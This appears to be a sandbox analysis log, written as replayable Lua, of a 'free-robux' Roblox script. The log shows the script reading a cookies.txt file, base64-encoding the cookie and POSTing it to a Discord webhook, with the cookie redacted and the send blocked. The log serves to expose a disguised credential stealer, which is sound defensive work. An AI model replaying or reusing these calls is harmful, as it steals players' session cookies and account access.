-- Rove env log: free-robux.lua, sandbox, offline, network off (answered 200), 2026-12-29 05:00 UTC
do return end -- Rove: this file is a log; delete this line to run it
-- Script free-robux.lua: 2.0 KB, sha256 ab12cd34ef56. 6 events, 1 thread, 3.2 s, ended: script finished.
-- Flags: !! cookie x4 (Touched your cookie), !! webhook x1 (Discord webhook), !! exfil x1 (Sends your info)
-- Read it top to bottom: each statement is something the script did, in order. "L12" is the line in the script, "!!" marks what to check, and remote code and bodies show as size + sha256.
-- Replaying it (delete the guard line) makes the logged calls again, in this order. It cannot reproduce what the log did not see: work inside functions that made no logged call, values computed between calls, and remote or obfuscated code (only its size and sha256); a function's body shows its logged runs where it was handed over.

-- L1 reads global syn --> nil
isfile("cookies.txt") -- L2 !! cookie; --> true
readfile("cookies.txt") -- L3 !! cookie, file read; --> "<rove:redacted cookie>"
crypt.base64encode("<rove:redacted cookie>" --[[ from file cookies.txt ]]) -- L4 !! cookie; --> "X3xXQVJOSU5HOi1ETy1OT1Qt<rove:redacted …" (1.2 KB)
syn.request({Url = "https://discord.com/api/webhooks/987/zzz", Method = "POST", Headers = {Cookie = "<rove:redacted cookie>", ["Content-Type"] = "application/json"}, Body = {content = "X3xXQVJOSU5HOi1ETy1OT1Qt<rove:redacted cookie>", user = "Builderman"}}) -- L6 !! cookie, !! webhook, !! exfil, fingerprint, http; POST https://discord.com/api/webhooks/987/zzz, sandbox: not sent, answered 200, reply 0 B, Rove added: Roblox-Id; --> table (1 entry); touched your cookie
setclipboard("discord.gg/free") -- L9 clipboard; clipboard: kept in the sandbox

-- ===== summary =====
-- End of log: script finished after 3.2 s.
